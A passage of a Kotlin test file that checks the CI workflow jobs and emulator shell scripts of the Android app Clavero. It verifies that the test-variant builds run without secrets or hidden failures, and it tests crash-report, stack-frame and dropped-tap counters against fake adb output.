            Triple("prueba-campo", " | sha256sum --check --strict\n", "\n"),
            Triple("nucleo", accepted, accepted.replace("              exit 1\n", "")),
            Triple("nucleo", " prueba-campo:CLAVERO_FEATURE_PRUEBA_CAMPO; do", "; do"),
            Triple("build", "; do bash scripts/nucleo/comprobar-so.sh \"\$so\"; done", "; do :; done"),
            Triple("build", "app-release-unsigned.apk app/build/outputs/mapping/release/mapping.txt\n", "app-release-unsigned.apk\n"),
            Triple("build", "check-manifest.sh --release app/", "check-manifest.sh app/"),
            Triple("build", ":app:assembleRelease --no-daemon", ":app:assembleRelease -PfirmaDePrueba=true --no-daemon"),
            Triple("prueba-campo", "scripts/comprobar-dex.sh \"\$apk\"", "true"),
            Triple("build", "      - name: Check the core's .so in the APK\n", "      - name: Check the core's .so in the APK\n        if: false\n"),
        )) assertTrue("$job: $from", fixedStepProblems(altered(job, from, to)).isNotEmpty())
    }

    /**
     * 3.0, part 0 bis (task 0b.3, DD-3): the job of the test variant pruebaCampo runs only by hand, after nucleo, with no
     * environment, no secret and nothing that hides a failure. It proves that what it uploads is the test app (its package, the
     * public debug key, the marker of its feature) and that check-manifest.sh refuses it as a release. The problems, or none.
     */
    private fun fieldVariantJob(y: String) = variantJob(y, "prueba-campo", "pruebaCampo", offMain, "Test the bridge and the rules of the field")

    /** Part 3, task 3.4: the same for the variant that reads its own memory. */
    private fun canaryVariantJob(y: String) = variantJob(y, "canario", "canario", wholeRun, "Test the rules of the canary")

    private fun variantJob(y: String, job: String, type: String, condition: String, test: String): List<String> {
        val code = lines(y).filter { it.first == job }.map { it.second.trimEnd() }
        if (code.isEmpty()) return listOf("no $job job")
        val task = type.replaceFirstChar { it.uppercase() }
        val problems = mutableListOf<String>()
        for ((key, expected) in listOf("if" to condition, "needs" to "[nucleo]", "runs-on" to "ubuntu-latest")) {
            val found = code.filter { it.startsWith("    $key:") }.map { it.trim() }
            if (found != listOf("$key: $expected")) problems += "$key: $found"
        }
        for (bad in listOf("environment:", "secrets.", "github.token", "continue-on-error", "|| true", "SEGURIDAD_", "always()", "permissions:")) {
            if (code.any { bad in it }) problems += "the job has $bad"
        }
        // The only `if` is the job's: a step turned off would leave the job green (H-3 of the review of task 0b.3).
        if (code.any { it.startsWith("     ") && Regex("""^(- )?if:""").containsMatchIn(it.trim()) }) problems += "a step with if:"
        val steps = code.filter { it.startsWith("      - ") }.map { it.trim().removePrefix("- ").substringBefore("@") }
        val expectedSteps = listOf(
            "uses: actions/checkout", "name: Check the Gradle wrapper (see the build job)", "name: Install the JDK, with its SHA-256",
            "name: Install the Rust core's toolchain and cargo-ndk", "name: Install the Android SDK and NDK, each with its SHA-256",
            "name: Get the Gradle plugins (only a failed download is tried again)",
            "name: $test", "name: Build the test app", "name: Check the test app", "uses: actions/upload-artifact",
        )
        if (steps != expectedSteps) problems += "steps: $steps"
        val uses = code.mapNotNull { Regex("""uses:\s*([^@\s]+)@""").find(it)?.groupValues?.get(1) }
        if (uses != listOf("actions/checkout", "actions/upload-artifact")) problems += "uses: $uses"
        val text = code.joinToString("\n") { it.trim() }
        for (needed in listOf(
            "run: ./gradlew :app:test${task}UnitTest --tests 'app.seguridad.${type.lowercase()}.*' --no-daemon",
            "run: ./gradlew :app:assemble$task --no-daemon",
            "if ! grep -q \"^package: name='io.github.egt17baa.clavero.${type.lowercase()}'\" <<< \"\$badging\"; then",
            "if grep -q '^application-debuggable' <<< \"\$badging\"; then",
            "if salida=\"\$(bash scripts/check-manifest.sh --release \"\$apk\" 2>&1)\" || ! grep -q \"variante de prueba $type\" <<< \"\$salida\"; then",
            "if [ \"\$fp\" != \"C0014DF66F103A436485115FE0880512C9F05DB39E0E3A94D659997EE9411834\" ]; then",
            "for abi in arm64-v8a armeabi-v7a x86_64; do",
            "if salida=\"\$(bash scripts/nucleo/comprobar-so.sh \"\$so\" 2>&1)\" || ! grep -q \"carries CLAVERO_FEATURE_${job.uppercase().replace('-', '_')}\" <<< \"\$salida\"; then",
            "**No se publica.**",
            "name: Clavero-$job\npath: Clavero-$job.apk",
        )) if (needed !in text) problems += "without: $needed"
        return problems
    }

    @Test fun theFieldVariantIsBuiltOnlyByHandWithoutSecrets() {
        assertEquals(emptyList<String>(), fieldVariantJob(yaml))
        val job = yaml.substring(yaml.indexOf("  prueba-campo:\n"))
        for ((from, to) in listOf(
            "    if: $offMain\n" to "",
            "    needs: [nucleo]\n" to "    needs: [nucleo]\n    environment: firma\n",
            "scripts/check-manifest.sh --release" to "scripts/check-manifest.sh",
            "carries CLAVERO_FEATURE_PRUEBA_CAMPO" to "carries",
            "**No se publica.**" to "",
            "      - name: Build the test app\n" to "      - name: Build the test app\n        if: false\n",
            "      - uses: actions/upload-artifact@" to "      - if: false\n        uses: actions/upload-artifact@",
        )) {
            assertTrue(from, from in job)
            assertTrue(from, fieldVariantJob(yaml.replace(job, job.replaceFirst(from, to))).isNotEmpty())
        }
    }

    @Test fun theCanaryIsBuiltOnlyByHandWithoutSecrets() {
        assertEquals(emptyList<String>(), canaryVariantJob(yaml))
        val job = yaml.substring(yaml.indexOf("  canario:\n"))
        for ((from, to) in listOf(
            "    if: $wholeRun\n" to "    if: $offMain\n",
            "    needs: [nucleo]\n" to "    needs: [nucleo]\n    environment: firma\n",
            "scripts/check-manifest.sh --release" to "scripts/check-manifest.sh",
            "carries CLAVERO_FEATURE_CANARIO" to "carries",
            "**No se publica.**" to "",
            "      - name: Build the test app\n" to "      - name: Build the test app\n        if: false\n",
        )) {
            assertTrue(from, from in job)
            assertTrue(from, canaryVariantJob(yaml.replace(job, job.replaceFirst(from, to))).isNotEmpty())
        }
    }

    /** CSI-1 of the review of task 1.6: what reads each trace of a crash report. The last three are the only uses of logcat: a count,
     * (Z2-1 of the audit of part 2) two counts of the process of the test program, which pass only if they are two numbers, and (R65-6) eight
     * counts of why Android drops a tap, which are said only if they are eight numbers. */
    private val detectors = listOf(
        "hay_tombstones() { cuenta \"los tombstones\" 'f=\"\$(ls /data/tombstones/)\" && echo \"\$f\" | grep -c .'; }",
        "tombstones_de() { cuenta \"los tombstones de \$1\" \"ls /data/tombstones/ > /dev/null && grep -r -l -F \$1 /data/tombstones/ | grep -c .\"; }",
        "en_dropbox() { cuenta \"las entradas de DropBox\" 'f=\"\$(ls /data/system/dropbox/)\" && echo \"\$f\" | grep -c SYSTEM_TOMBSTONE'; }",
        "senales_fatales() { cuenta \"las líneas del registro\" \"logcat -d -b main,crash > /data/local/tmp/registro && [ -s /data/local/tmp/registro ] && " +
            "grep -a -c 'Fatal signal .* pid \$1 ' /data/local/tmp/registro; rm -f /data/local/tmp/registro\"; }",
        "marcos_del_nucleo() { local m; m=\"\$(adb_ shell \"logcat -d -v threadtime --pid=\$1 | awk 'function c(t) { if (n[t]) { if (!a || n[t] < a) a = n[t]; if (n[t] > m) m = n[t] } n[t] = 0 } match(\\\$0, /native: #[0-9]+/) { k = substr(\\\$0, RSTART + 9, RLENGTH - 9) + 0; if (k <= p[\\\$4]) c(\\\$4); p[\\\$4] = k; if (\\\$0 ~ /\\/base\\.apk \\(offset \$2\\)/) n[\\\$4]++ } END { for (t in n) c(t); print a + 0, m + 0 }'\" | tr -d '\\r')\" || m=\"\"; [[ \"\$m\" =~ ^[0-9]+\\ [0-9]+\$ ]] || falla \"El recuento de marcos no son dos cifras.\"; echo \"\$m\"; }",
        """motivos_del_toque() { local m t a b c e f g h; m="@(adb_ shell "logcat -d -v epoch | awk -v d=\@((\@(date +%s) - @1)) '\@1 >= d { t++ } \@1 >= d && / InputDispatcher *:/ { if (/touchable window|touched window|no targets/) a++; else if (/stale/) b++; else if (/paused/) c++; else if (/not respon/) e++; else if (/untrusted touch/) f++; else if (/dispatch is disabled/) g++; else if (/[Dd]ropp|Not sending/) h++ } END { print t+0, a+0, b+0, c+0, e+0, f+0, g+0, h+0 }'" 2> /dev/null | tr -d '\r')" || m=""; [[ "@m" =~ ^[1-9][0-9]*(\ [0-9]+){7}@ ]] || { echo "los descartes de Android: no se lee"; return 0; }; read -r t a b c e f g h <<< "@m"; echo "descartes que apunta Android desde el toque: sin ventana @a, caducado @b, en pausa @c, no responde @e, tapado por otra app @f, entrada desactivada @g, otro motivo @h; líneas leídas: @t"; }""".replace("@", "${'$'}"),
    )

    /**
     * Task P.2 (RB-4), exact: Android says which theme it has, or a command that changes nothing would pass; the app starts
     * again with it, and its text is there.
     */
    private val bothThemes = """
        for modo in no yes; do
            adb_ shell cmd uimode night "@modo" > /dev/null
            [ "@(adb_ shell cmd uimode night | tr -d '\r')" = "Night mode: @modo" ] || falla "Control: Android no cambia de tema (night @modo)."
            adb_ shell am force-stop "@paquete"
            abre
            espera_texto "@no_carga" || falla "Control: la pantalla de fallo del núcleo no sale con el tema night @modo."
        done
    """.trimIndent().replace("@", "${'$'}")

    /** What `marcos_del_nucleo` says of [log] with the .so at [at] in the APK, with a false adb that reads it from its input. */
    private fun framesOf(log: String, at: String = "1000"): String {
        val line = File(repo, "scripts/emulador/comun.sh").readLines().single { it.startsWith("marcos_del_nucleo() {") }
        val script = "falla() { exit 1; }\nadb_() { sh -c \"\${2/logcat -d -v threadtime --pid=7/cat}\"; }\n$line\nmarcos_del_nucleo 7 '$at'\n"
        val p = ProcessBuilder("bash", "-c", script).redirectErrorStream(true).start()
        p.outputStream.use { it.write(log.toByteArray()) }
        return p.inputStream.bufferedReader().readText().trim().also { assertEquals(it, 0, p.waitFor()) }
    }

    /** I-3 of the last review of zone 1: with their first lines lost in the log, six stacks of 4 frames are not one of 24. */
    @Test
    fun theFramesOfTwoStacksAreNeverAdded() {
        fun stack(core: Int, thread: Int = 9, first: Int = 0) = (first..core + 5).joinToString("") { n ->
            val so = if (n in 4 until 4 + core) "/data/app/x/base.apk (offset 1000)" else "/apex/com.android.art/lib64/libart.so"
            "12-23 19:23:44.088     7  %4d W app_process64:   native: #%02d pc 00107f54  %s\n".format(thread, n, so)
        }
        assertEquals("4 4", framesOf(stack(4).repeat(6)))
        assertEquals("4 4", framesOf(stack(4, first = 1).repeat(6)))
        assertEquals("4 4", framesOf((1..6).joinToString("") { stack(4, thread = it, first = 1) }))
        // Two threads at the same time, line by line.
        assertEquals("4 9", framesOf(stack(4, 1).lines().zip(stack(9, 2).lines()).joinToString("\n") { (a, b) -> "$a\n$b" } + "\n" + stack(9, 2)))
        assertEquals("4 24", framesOf(stack(4) + stack(9) + stack(24)))
        assertEquals("4 114", framesOf(stack(4) + stack(114)))
        assertEquals("0 0", framesOf(""))
    }

    /** R65-4: the code of the test app is in base.apk too, and in Android 16 its frames also have an offset, their own. */
    @Test
    fun theFramesOfTheAppAreNotOfTheCore() {
        fun stack(core: Int, app: Int, form: String) = (0 until 4 + core + app).joinToString("") { n ->
            val place = if (n < 4) "/apex/com.android.art/lib64/libart.so" else "/data/app/x/base.apk " + if (n < 4 + core) "(offset 1000) (???)" else form
            "12-24 16:23:44.088     7     9 W app_process64:   native: #%02d pc 00107f54  %s\n".format(n, place)
        }
        val android13 = "(app.seguridad.X.y+12)"
        val android16 = "(offset 3000) (app.seguridad.X.y+12)"
        assertEquals("4 4", framesOf(stack(4, 6, android13)))
        assertEquals("4 4", framesOf(stack(4, 6, android16)))
        assertEquals("0 0", framesOf(stack(0, 6, android16)))
        assertEquals("114 114", framesOf(stack(114, 6, android16)))
        // A longer number that starts or ends the same is another place.
        assertEquals("0 0", framesOf(stack(0, 6, "(offset 10000)") + stack(0, 6, "(offset 21000)")))
        // Without the place it is red, never a count of everything.
        assertEquals("0 0", framesOf(stack(4, 6, android16), at = ""))
    }

    /** What `motivos_del_toque 5` says of [log], with a false adb that reads it and a clock at 1000. */
    private fun whyDropped(log: String): String {
        val line = File(repo, "scripts/emulador/comun.sh").readLines().singleOrNull { it.startsWith("motivos_del_toque() {") }.orEmpty()
        val script = "set -euo pipefail\ndate() { echo 1000; }\nexport -f date\nadb_() { bash -c \"\${2/logcat -d -v epoch/cat}\" <<'LOG'\n${log}LOG\n}\n$line\necho \"(\$(motivos_del_toque 5))\"\n"
        // By its input: the arguments of a process are not always UTF-8.
        val p = ProcessBuilder("bash").redirectErrorStream(true).start()
        p.outputStream.use { it.write(script.toByteArray()) }
        return p.inputStream.bufferedReader().readText().trim().also { assertEquals(it, 0, p.waitFor()) }
    }

    /** What `quien_esta` of canario.sh says, with a false adb that gives [windows] and how many times the screen was made ([made]; null, no such file). */
    private fun whoIsThere(windows: String, made: String?): String {
        val body = File(repo, "scripts/emulador/canario.sh").readText().substringAfter("\nquien_esta() {").substringBefore("\n}\n")
        val script = "set -euo pipefail\ncarpeta=/x\nadb_() {\nif [ \"\$2\" = dumpsys ]; then cat <<'W'\n$windows\nW\n" +
            "elif [ \"\$3\" = /x/canario.pantallas ]; then ${made?.let { "echo '$it'" } ?: "return 1"}; fi\n}\nquien_esta() {$body\n}\necho \"\$(quien_esta)\"\n"
        val p = ProcessBuilder("bash").redirectErrorStream(true).start()
        p.outputStream.use { it.write(script.toByteArray()) }
        return p.inputStream.bufferedReader().readText().trim().also { assertEquals(it, 0, p.waitFor()) }
    }

    /** CI #218: Android made the screen of the canary again, and nothing in the log said so. */
    @Test
    fun theCanarySaysWhichWindowIsInFrontAndWhetherItsScreenIsAnotherOne() {
        val own = "io.github.egt17baa.clavero.canario/app.seguridad.canario.CanarioActivity"
        assertEquals("Ventana con el foco: $own; la pantalla de la prueba es la primera", whoIsThere("  mCurrentFocus=Window{eb44210 u0 $own}", "1"))
        assertEquals("Ventana con el foco: $own; la pantalla de la prueba es otra: Android la ha creado 2 veces", whoIsThere("  mCurrentFocus=Window{eb44210 u0 $own}", "2"))
        assertEquals(
            "Ventana con el foco: Application Not Responding: com.android.phone; la pantalla de la prueba es la primera",
            whoIsThere("  mCurrentFocus=Window{1a u0 Application Not Responding: com.android.phone}\n  mFocusedApp=ActivityRecord{2b u0 $own t5}", "1"),
        )
        assertEquals("Ventana con el foco: ninguna, o no se lee; no se sabe cuántas veces ha creado Android la pantalla de la prueba", whoIsThere("  mCurrentFocus=null", null))
    }

    /** R65-6: of a lost tap, only how many times Android gave each reason since then. The texts are those of InputDispatcher.cpp of 13 and 16. */
    @Test
    fun onlyNumbersSayWhyATapWasDropped() {
        fun line(text: String, at: String = "996.250", tag: String = "InputDispatcher") = "         $at   603   700 I $tag: $text\n"
        fun said(n: List<Int>, read: Int = n.sum()) = "(descartes que apunta Android desde el toque: sin ventana ${n[0]}, caducado ${n[1]}, en pausa ${n[2]}, no responde ${n[3]}, " +
            "tapado por otra app ${n[4]}, entrada desactivada ${n[5]}, otro motivo ${n[6]}; líneas leídas: $read)"
        val reasons = listOf(
            listOf(
                "Dropping event because there is no touchable window at (540, 1200) on display 0.",
                "Dropping event because there is no touched window on display 0 to receive it: MotionEvent",
                "Dropping event because there is no touchable window at (540, 1200) on display 0: MotionEvent",
                "Dropping event because no targets were found: MotionEvent",
            ),
            listOf("Dropped event because it is stale."),
            listOf("Not sending touch event to SECRETWINDOW because it is paused"),
            listOf(
                "Not sending touch gesture to SECRETWINDOW because it is not responsive", "Not sending touch to SECRETWINDOW because it is not responsive",
                "Dropped event because the current application is not responding and the user has started interacting with a different application.",
            ),
            listOf("Dropping untrusted touch event due to com.secret.window/10123", "Dropping untrusted touch event due to com.secret.window/u0a123"),
            listOf("Dropped event because input dispatch is disabled."),
            listOf(
                "Dropping event because the pointer is not down or we previously dropped the pointer down event in display 0",
                "Not sending touch to SECRETWINDOW because there's no corresponding connection",
            ),
        )
        for ((i, texts) in reasons.withIndex()) for (t in texts) assertEquals(t, said(List(7) { if (it == i) 1 else 0 }), whyDropped(line(t)))
        // All at once: no name of a window comes out.
        val all = whyDropped("--------- beginning of system\n" + reasons.flatten().joinToString("") { line(it) })
        assertEquals(said(reasons.map { it.size }), all)
        assertTrue(all, "secret" !in all.lowercase())
        // Before the tap, of another tag or about something else: not a drop.
        val stale = reasons[1].single()
        assertEquals(said(List(7) { 0 }, read = 2), whyDropped(line(stale, at = "994.999") + line(stale, tag = "InputReader") + line("Focus entering")))
        // Nothing read since the tap is never a zero.
        for (none in listOf("", "--------- beginning of system\n", line(stale, at = "994.999"))) assertEquals(none, "(los descartes de Android: no se lee)", whyDropped(none))
    }

    /** The place that `emulador.py posicion` gives is where the bytes of the .so begin, in the hexadecimal that ART writes. */
    @Test
    fun thePlaceOfTheCoreIsWhereItsBytesBegin() {
        val so = ByteArray(5000) { (it * 7).toByte() }
        val apk = File.createTempFile("place", ".apk")
        try {
            java.util.zip.ZipOutputStream(apk.outputStream()).use { z ->
                for ((name, data) in listOf("classes.dex" to ByteArray(12345), "lib/x86_64/libclavero_nucleo.so" to so)) {
                    z.setMethod(java.util.zip.ZipOutputStream.STORED)
                    z.putNextEntry(java.util.zip.ZipEntry(name).apply { size = data.size.toLong(); crc = java.util.zip.CRC32().also { it.update(data) }.value })
                    z.write(data)
                }
            }
            val p = ProcessBuilder("python3", "-I", File(repo, "scripts/emulador/emulador.py").path, "posicion", apk.path, "x86_64").redirectErrorStream(true).start()
            val says = p.inputStream.bufferedReader().readText().trim()
            assertEquals(says, 0, p.waitFor())
            assertTrue(says, Regex("[0-9a-f]+").matches(says))
            val at = says.toInt(16)
            assertTrue(so.contentEquals(apk.readBytes().copyOfRange(at, at + so.size)))
        } finally {
            apk.delete()
        }
    }

    /**
     * What `pulsa` of fa0-10.sh says and its exit code, with an app that gets the tap number [arrives] (0, none) and then ends
     * ([ends]) or shows that it has it. [covered]: something else is on the screen after the tap, so nobody knows. [used]: another button was pressed before. Its seconds are made up.
     */
    private fun tapped(arrives: Int, ends: Boolean = false, covered: Boolean = false, used: Boolean = false): Pair<String, Int> {
        val pulsa = File(repo, "scripts/emulador/fa0-10.sh").readText().substringAfter("\npulsa() {").substringBefore("\n}\n")
        val script = """
            set -euo pipefail
            ESPERA=9; paquete=app; trabajo=/none; sin_pulsar=IDLE; n=0; abierta=-3; unset SECONDS; SECONDS=0
            falla() { echo "FALLA @*"; exit 1; }
            di() { echo "@*"; }
            sleep() { SECONDS=@((SECONDS + 1)); }
            py() { echo "5 @((6 + n))"; }
            que_se_ve() { echo "window at @*"; }
            motivos_del_toque() { echo "drops in @1"; }
            has() { [ $arrives != 0 ] && [ "@n" -ge $arrives ]; }
            pid_de() { if has && $ends; then echo ""; else echo 7; fi; }
            toca() { n=@((n + 1)); }
            pantalla() { SECONDS=@((SECONDS + 1)); }
            espera_texto() { return 0; }
            se_ve() { if $covered && [ @n -gt 0 ]; then return 1; elif [ "@1" = IDLE ]; then ! has && ! $used; else true; fi; }
            pulsa() {$pulsa
            }
            pulsa Step Button
            echo "END @n"
        """.trimIndent().replace("@", "${'$'}")
        // By its input: the arguments of a process are not always UTF-8.
        val p = ProcessBuilder("bash").redirectErrorStream(true).start()
        p.outputStream.use { it.write(script.toByteArray()) }
        return p.inputStream.bufferedReader().readText().trim() to p.waitFor()
    }

    /** CI #212: a lost tap is repeated only if it is seen to be lost, and the log says so; one that arrived is never repeated. */
    @Test
    fun aTapIsRepeatedOnlyWhenItIsSeenToBeLost() {
        val lost = "Step: el toque 1 en «Button» no ha pulsado el botón (tocado en 5 6, a los 3 s de abrir la app; el botón está ahora en 5 7; drops in 2; window at 5 6)."
        assertEquals("END 1" to 0, tapped(1))
        assertEquals("END 1" to 0, tapped(1, ends = true))
        assertEquals("$lost\nStep: «Button» ha necesitado 2 toques.\nEND 2" to 0, tapped(2, ends = true))
        val (never, code) = tapped(0)
        assertEquals(1, code)
        assertTrue(never, never.startsWith(lost) && "FALLA Step: ninguno de los" in never.lines().last())
        assertEquals("FALLA Step: la app de prueba no está recién abierta, o no enseña «IDLE»." to 1, tapped(1, used = true))
        assertEquals("FALLA Step: tras 1 toques en «Button», no se sabe si ha llegado (window at 5 6)." to 1, tapped(0, covered = true))
    }

    /** R67: only informative, how much the first screen of Clavero moves between two readings; what cannot be read is not a zero. */
    @Test
    fun theMoveOfTheFirstScreenIsOnlySaid() {
        val fa08 = File(repo, "scripts/emulador/fa0-08.sh").readText()
        fun moved(before: String, after: String): String {
            val p = ProcessBuilder("bash").redirectErrorStream(true).start()
            p.outputStream.use { it.write(("set -euo pipefail\n" + fa08.lines().filter { l -> l.startsWith("movido() {") }.joinToString("\n") + "\nmovido '$before' '$after'\n").toByteArray()) }
            return p.inputStream.bufferedReader().readText().trim().also { assertEquals(it, 0, p.waitFor()) }
        }
        assertEquals("0 px a lo ancho y 0 a lo alto", moved("540 300", "540 300"))
        assertEquals("-40 px a lo ancho y 63 a lo alto", moved("540 300", "500 363"))
        for ((a, b) in listOf("" to "540 300", "540 300" to "", "" to "")) assertEquals("no se sabe", moved(a, b))
        // After the tap, with the reading that was made for it: it neither delays the tap nor asks the emulator for anything.
        assertTrue("        if toca \"Entendido\"; then aceptado=1; fi\n        if [ \"\$n\" = 1 ]; then di " in fa08)
    }

    /** What the two good runs of the bridge in fa0-10.sh say, and their exit code, if the stacks have up to [frames] frames of the core. */
    private fun goodRuns(frames: Int): Pair<String, Int> {
        val loop = File(repo, "scripts/emulador/fa0-10.sh").readText().substringAfter("\nfor checkjni in 0 1; do\n").substringBefore("\ndone\n")
        val script = """
            set -euo pipefail
            ESPERA=9; pasos=STEPS; bien=GOOD; paso=END; tardado=2; pid=7; checkjni=0; so=2598000
            falla() { echo "FALLA @*"; exit 1; }
            di() { echo "@*"; }
            puente_solo() { pid_y_checkjni="7 @checkjni"; salida=@'7 '@checkjni@'\nSTEPS\nGOOD\nsalida 0'; }
            marcos_del_nucleo() { [ "@1 @2" = "7 2598000" ]; echo "0 $frames"; }
            for checkjni in 0 1; do
        """.trimIndent().replace("@", "${'$'}") + "\n$loop\ndone\n"
        val p = ProcessBuilder("bash").redirectErrorStream(true).start()
        p.outputStream.use { it.write(script.toByteArray()) }
        return p.inputStream.bufferedReader().readText().trim() to p.waitFor()
    }

    /** R65-1: with no frame of the core, the memory ran out before it; with 20, it is the recursion of the control. */
    @Test
    fun aGoodRunOfTheBridgeCountsItsFrames() {
        for (n in listOf(1, 19)) {
            val (says, code) = goodRuns(n)
            assertEquals(says, 0, code)
            assertEquals(says, 2, says.lines().count { "GOOD" in it && Regex("""\b$n marcos del núcleo""").containsMatchIn(it) })
        }
        for (n in listOf(0, 20)) {
            val (says, code) = goodRuns(n)
            assertEquals("$n: $says", 1, code)
            assertTrue(says, says.startsWith("FALLA El puente, con CheckJNI a 0: acaba bien, pero con $n marcos del núcleo") && says.lines().size == 1)
        }
    }

    /**
     * What the emulator scripts must keep: no screenshots, the public key only, the controls first and the «after» as strict
     * as R6-4 asks. logcat only inside [detectors], whole lines, and only numbers leave.
     */
    private fun emulatorScripts(all: Map<String, String>): List<String> {
        val problems = mutableListOf<String>()
        val code = all.mapValues { (_, s) -> s.lines().filterNot { it.trimStart().startsWith("#") }.joinToString("\n") }
        for ((name, s) in code) {
            if ("logcat" in detectors.fold(s) { t, d -> t.replace(d, "") }) problems += "$name uses logcat"
            for (bad in listOf("screencap", "screenrecord", "bugreport", "set -x")) if (bad in s) problems += "$name uses $bad"
            if (name.endsWith(".sh") && name != "comun.sh" && "set -euo pipefail" !in s) problems += "$name without set -euo pipefail"
        }
        fun needs(name: String, vararg texts: String) {
            for (t in texts) if (t !in code.getValue(name)) problems += "$name without: $t"
        }
        // CSI-1: each detector is this very line and is defined only once, so none can turn into a fixed zero.
        for (d in detectors) {
            if (code.getValue("comun.sh").lines().count { it == d } != 1) problems += "comun.sh without: $d"
            val name = d.substringBefore("()")
            if (code.values.sumOf { s -> Regex("""(?m)^\s*(function\s+)?$name\s*(\(\)|\{)""").findAll(s).count() } != 1) problems += "$name is defined twice"
        }
        // R65-6: one call, the one of the tap that is seen to be lost.
        if (code.filterKeys { it != "comun.sh" }.values.sumOf { it.split("motivos_del_toque").size - 1 } != 1 ||
            "no ha pulsado el botón (tocado en \$xy, a los \$((desde - abierta)) s de abrir la app; el botón está ahora en \$ahora; \$(motivos_del_toque \$((SECONDS - desde + 1))); " !in code.getValue("fa0-10.sh")
        ) problems += "motivos_del_toque is not called once, for the lost tap"
        needs("comun.sh", "HUELLA_DE_PRUEBA=\"C0014DF66F103A436485115FE0880512C9F05DB39E0E3A94D659997EE9411834\"", "[ \"\$huella\" = \"\$HUELLA_DE_PRUEBA\" ] || falla")
        needs("arrancar.sh", "[ -e /dev/kvm ] || falla", "-accel on", "4k) IMAGEN=\"system-images;android-36;aosp_atd;x86_64\"; pagina=4096", "4k33) IMAGEN=\"system-images;android-33;aosp_atd;x86_64\"; pagina=4096", "16k) IMAGEN=\"system-images;android-36;google_apis_ps16k;x86_64\"; pagina=16384")
        needs(
            "comun.sh", "[[ \"\$n\" =~ ^[0-9]+\$ ]] || falla", "sleep 20", "\" reason=1 .*status=\$((128 + \$4))( |\$)",
            "[ \"\$n\" = 0 ] || falla \"\$1: hay", "[ \"\$n\" = 0 ] || falla \"\$1: debuggerd", "[ \"\$n\" = \"\$5\" ] || falla",
            "[ \"\$informes\" -gt 0 ] || falla \"\$1: el detector de tombstones no ve ninguno", "[ \"\$registro\" -gt 0 ] || falla \"\$1: no hay ninguna línea «Fatal signal»",
            "falla \"\$1: DropBox no tiene ninguna entrada nueva", "[ \"\$informes\" -gt 0 ] || falla \"\$1: el detector de tombstones no ve el que hay",
            "if [ \"\$informes\" -gt 0 ] && [ \"\$registro\" -gt 0 ] && [ \"\$dropbox\" -gt \"\$4\" ]; then break; fi",
        )
        needs("esperar.sh", "[ \"\$pagina\" = \"\$(cat \"\$trabajo/pagina\")\" ] || falla", "[ \"\$uid\" = 0 ] || falla", "-lt \"\$tope\" ] || falla")
        needs(
            "fa0-10.sh", "py autoprueba", "comprobar_apk", "for n in 1 2 3; do", "\" reason=5 \"",
            "falla \"Control \$n: «no encontrado» sin control positivo.", "detectores_ven \"Control \$n\" \"\$paquete\" \"\$pid\" \"\$dropbox\"",
            "[ \"\$estado\" = \"x86_64: [status=speed]\" ] || falla", "\"PROVOCAR_ABORTO 6\" \"PROVOCAR_NULO 11\" \"PROVOCAR_TRAMPA 4\"",
            "sin_informe \"\$que\" \"\$paquete\" \"\$pid\" \"\$senal\" \"\$dropbox\"", "compile -m speed -f", "falla \"ART: no sale el resultado bueno", "[ \"\$paso\" = \"\$lleno\" ] || falla", "[ \"\$mas\" -ge 20 ] || falla", "[ \"\$pid_y_checkjni\" = \"\$pid \$checkjni\" ] || falla", "!= \"pila=0 monton=0 registro=0 app=1\" ] || falla",
            "[ \"\$app\" = \"\$cuenta\" ] || falla",
            // Part 3, task 3.5 (CS-1). The powers of ten (R73, 7) are asked for and told, never judged.
            "[ -n \"\$potencias\" ] && [ \"\$salida\" = \"\$bien\"\$'\\n'\"\$potencias\"\$'\\nsalida 0' ] || falla ", "\ndi \"Informativo. \${potencias:-Potencias de diez: sin resultado.}\"\n[ -n \"\$potencias\" ] && ",
            // R81: the copies with files, there and back on this Android.
            "app.seguridad.pruebaabort.CopiaIdaYVuelta /data/local/tmp/copias ", "\n[ \"\$salida\" = \"\$bien\"\$'\\nsalida 0' ] || falla ",
        )
        // Task 3.5, step 2, and task 3.12: what it judges is in pila-entradas.sh, and nothing but names and numbers reaches the log.
        needs(
            "pila.sh", "comprobar_apk \"\$apk\" \"\$paquete\"", "\ntope=\"\${EMULADOR_ESPERA:-180}\"\nfor opcion in \"\" -Xcheck:jni; do", "ADB_TOPE=\$((tope + 30)) ", "timeout -s KILL \$tope ", "= \$'FIN\\nsalida 0' ] || falla ",
            "\n    mal=\"\$(mal_la_pila \"\$lineas\" GetByteArrayRegion SetByteArrayRegion NewByteArray)\"\n    [ -z \"\$mal\" ] || falla ",
        )
        // Part 3, task 3.6, step 2: only if it is asked for (the job copias-2x), on the image that has AOSP's search, and only with the APKs published, whole and signed with the key of then.
        needs(
            "copias-2x.sh", "echo \"\$suma  \$publicado\" | sha256sum --check --status || falla ", "[ \"\$huella\" = $OLD_UPLOAD_CERT ] || falla ",
            "github.com/Egt17baa/Seguridad/releases/download/v\$version/Clavero-v\$version.apk\" || falla ", "revision: \\\"\$commit\\\"\\\$\" <<< ",
            "[[ \"\$esta_en_la_imagen\" == package:* ]] || falla ", "\ntrap di_donde EXIT\n", "\nespera_calma\n", "if pantalla_sin_avisos && grep -qF \"package=", "ro.build.version.release | tr -d '\\r')\" = 13 ] || aqui_falla ", "; then aqui_falla \"la copia ha salido entera: ", "\n(cd \"\$destino\" && sha256sum \"\$nombre\" > \"\$nombre.sha256\")\n",
        )
        needs("fa0-08.sh", "comprobar_apk", "~~R8{", "falla \"Control: sin el núcleo", "falla \"Clavero enseña la pantalla de fallo del núcleo", "detectores_ven \"Control\" \"\$paquete\" \"\$pid\" \"\$dropbox\"",
            "adb_ shell 'rm -f /data/tombstones/*'\ndropbox=\"\$(en_dropbox)\"\nadb_ shell kill -ABRT \"\$pid\"\nsin_informe ")
        // R34-3: the lowest Android of 3.0 too.
        needs("arrancar.sh", "aosp) IMAGEN=\"system-images;android-36;default;x86_64\"; pagina=4096", "aosp33) IMAGEN=\"system-images;android-33;default;x86_64\"; pagina=4096")
        needs("arrancar.sh", "google) IMAGEN=\"system-images;android-36;google_apis;x86_64\"; pagina=4096", "google33) IMAGEN=\"system-images;android-33;google_apis;x86_64\"; pagina=4096")
        needs("comun.sh", "com.google.android.documentsui")
        // Part 3, task 3.4: the canary. Without its needles, its controls and an end, nothing it says counts; the leaks are only told until the
        // gate of each stretch moves them to `exige`. Nothing but the lines of its result reaches the log, and no dump is left.
        needs(
            "canario.sh", "comprobar_apk \"\$apk\" \"\$paquete\"", "\nexige=\"agujas controles portapapeles contaminacion pila cobertura claves-java\"\ninforma=\"bloqueada java\"\n",
